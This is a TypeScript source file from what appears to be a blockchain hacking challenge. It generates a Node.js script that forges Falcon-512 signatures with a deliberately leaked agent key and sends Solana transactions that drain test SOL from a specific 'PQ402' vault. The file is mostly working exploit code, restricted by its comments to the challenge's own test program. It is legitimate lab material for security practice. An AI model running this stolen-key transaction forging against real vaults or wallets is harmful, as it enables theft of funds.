import type { RobConfig } from './config';

/** The visitor's own attack, as one file. The leaked key and the addresses are in it, and it sends to the chain itself, so it needs nothing from us. */
export const attackScript = ({ vault, program, network, shop, rpcUrl, leaked }: RobConfig) => String.raw`// Your own attack on the PQ402 vault. Test SOL only.
//   npm install @noble/post-quantum
//   node attack.mjs
// You may attack this one program and this one vault, and send payments to the shop. Leave everything else alone.
import { createHash, createPrivateKey, createPublicKey, generateKeyPairSync, randomBytes, sign } from 'node:crypto';
import { falcon512padded } from '@noble/post-quantum/falcon.js';

const vault = '${vault}', program = '${program}';
const shop = '${shop}', network = '${network}';
const rpcUrl = process.env.RPC_URL ?? '${rpcUrl}';

// ---- Change this part ----
const AMOUNT = 1_000_000n;           // Lamports to ask for. 1 SOL is 1,000,000,000.
const TO = wallet().address;         // Who gets them: a new address here. Try the variable "shop" too.
const attack = pay;                  // Or write your own function that returns { program, accounts, data }.
// --------------------------

function pay(state, payer) {
  const reference = randomBytes(32), until = u64(Math.floor(Date.now() / 1000) + 600), agentHash = state.subarray(88, 120);
  const body = join(un58(TO), u64(AMOUNT), reference);
  const message = join(pad('pq402-guard/v1'), [16], un58(network), un58(program), un58(vault), state.subarray(56, 88), agentHash, state.subarray(16, 24), until, hash(body));
  const signature = falcon512padded.sign(hash(message), Buffer.from(leakedKey(), 'base64'));
  return {
    program, data: join([9], u64(AMOUNT), reference, state.subarray(16, 24), until, signature),
    accounts: [w(payer, true), w(vault), r(derive('key', agentHash)), w(TO), w(derive('to', un58(vault), un58(TO))), r(SYSTEM)],
  };
}

// Your fee wallet. It needs a little test SOL. FEE_KEY can hold one of your own test wallets, as base58.
const SYSTEM = '11111111111111111111111111111111';
const fees = wallet(process.env.FEE_KEY);
if (!process.env.FEE_KEY) {
  try { await rpc('requestAirdrop', [fees.address, 10_000_000]); } catch { throw new Error('This node gives no test SOL. Get some for ' + fees.address + ' at https://faucet.solana.com, and set FEE_KEY to that wallet’s key: ' + fees.secret); }
  for (let i = 0; i < 60 && !(await rpc('getBalance', [fees.address, { commitment: 'confirmed' }])).value; i++) await wait(500);
}
const { value: funds } = await rpc('getBalance', [fees.address, { commitment: 'confirmed' }]);
if (funds < 10_000) throw new Error('Your fee wallet ' + fees.address + ' has ' + funds + ' lamports, and an attack needs at least 10,000. Nothing was sent.');
const account = await rpc('getAccountInfo', [vault, { encoding: 'base64', commitment: 'confirmed' }]);
const instruction = attack(Buffer.from(account.value.data[0], 'base64'), fees.address);
const { value: { blockhash } } = await rpc('getLatestBlockhash', [{ commitment: 'confirmed' }]);
const sent = await rpc('sendTransaction', [build(instruction, blockhash).toString('base64'), { encoding: 'base64', skipPreflight: true }]);
console.log('Sent', sent);
let result = null;
for (let i = 0; i < 60 && !result; i++) { await wait(500); result = await rpc('getTransaction', [sent, { encoding: 'json', commitment: 'confirmed', maxSupportedTransactionVersion: 1 }]); }
if (!result) console.log('Not confirmed yet. Look it up before you send it again.');
else { console.log(result.meta.err ? 'Refused: ' + JSON.stringify(result.meta.err) : 'It went through.'); console.log(result.meta.logMessages.join('\n')); }

// The agent’s leaked key, a Falcon-512 key.
function leakedKey() { return '${leaked.agent}'; }

// Helpers.
function w(address, signer = false) { return { address, signer, writable: true }; }
function r(address) { return { address, signer: false, writable: false }; }
function wait(ms) { return new Promise((resolve) => setTimeout(resolve, ms)); }
function join(...parts) { return Buffer.concat(parts.map((part) => Buffer.from(part))); }
function hash(data) { return createHash('sha256').update(data).digest(); }
function pad(text) { const out = Buffer.alloc(24); out.write(text); return out; }
function u64(n) { const out = Buffer.alloc(8); out.writeBigUInt64LE(BigInt(n)); return out; }
async function rpc(method, params) {
  const answer = await (await fetch(rpcUrl, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ jsonrpc: '2.0', id: 1, method, params }) })).json();
  if (answer.error) throw new Error(method + ': ' + answer.error.message);
  return answer.result;
}
function b58(bytes) {
  const letters = '123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz';
  let n = BigInt('0x0' + Buffer.from(bytes).toString('hex')), out = '';
  while (n) { out = letters[Number(n % 58n)] + out; n /= 58n; }
  for (const byte of bytes) { if (byte) break; out = '1' + out; }
  return out;
}
function un58(text) {
  const letters = '123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz', zeros = text.match(/^1*/)[0].length;
  let n = 0n;
  for (const c of text) n = n * 58n + BigInt(letters.indexOf(c));
  const hex = n ? n.toString(16) : '';
  return Buffer.concat([Buffer.alloc(zeros), Buffer.from(hex.length % 2 ? '0' + hex : hex, 'hex')]);
}
function wallet(secret) {
  const key = secret ? createPrivateKey({ key: join(Buffer.from('302e020100300506032b657004220420', 'hex'), un58(secret).subarray(0, 32)), format: 'der', type: 'pkcs8' }) : generateKeyPairSync('ed25519').privateKey;
  const open = createPublicKey(key).export({ format: 'der', type: 'spki' }).subarray(-32), seed = key.export({ format: 'der', type: 'pkcs8' }).subarray(-32);
  return { key, address: b58(open), secret: b58(join(seed, open)) };
}
// A program's address must not be a point on the Ed25519 curve.
function derive(name, ...seeds) {
  for (let bump = 255; ; bump--) { const found = hash(join(Buffer.from(name), ...seeds, [bump], un58(program), Buffer.from('ProgramDerivedAddress'))); if (!onCurve(found)) return b58(found); }
}
function onCurve(bytes) {
  const p = 2n ** 255n - 19n, mod = (n) => ((n % p) + p) % p, power = (b, e) => { let out = 1n; for (b = mod(b); e; e >>= 1n, b = b * b % p) if (e & 1n) out = out * b % p; return out; };
  const y = mod(BigInt('0x' + Buffer.from(bytes).reverse().toString('hex')) & (2n ** 255n - 1n)), d = mod(-121665n * power(121666n, p - 2n));
  const x2 = mod((y * y - 1n) * power(d * y * y + 1n, p - 2n));
  return x2 === 0n || power(x2, (p - 1n) / 2n) === 1n;
}
// One signer and one instruction, with a compute limit.
function build(ix, blockhash) {
  const BUDGET = 'ComputeBudget111111111111111111111111111111', all = new Map([[fees.address, { signer: true, writable: true }]]);
  for (const a of [...ix.accounts, r(ix.program), r(BUDGET)]) { const old = all.get(a.address); all.set(a.address, { signer: a.signer || !!old?.signer, writable: a.writable || !!old?.writable }); }
  const list = [...all].sort((a, b) => (b[1].signer - a[1].signer) || (b[1].writable - a[1].writable)), at = (address) => list.findIndex(([known]) => known === address);
  const size = (n) => (n < 128 ? [n] : [(n & 127) | 128, n >> 7]), readonly = list.filter(([, a]) => !a.signer && !a.writable).length;
  const limit = Buffer.alloc(5); limit[0] = 2; limit.writeUInt32LE(300_000, 1);
  const one = (id, accounts, data) => join([at(id)], size(accounts.length), accounts.map((a) => at(a.address)), size(data.length), data);
  const message = join([1, 0, readonly], size(list.length), ...list.map(([address]) => un58(address)), un58(blockhash), [2], one(BUDGET, [], limit), one(ix.program, ix.accounts, ix.data));
  return join([1], sign(null, message, fees.key), message);
}
`;
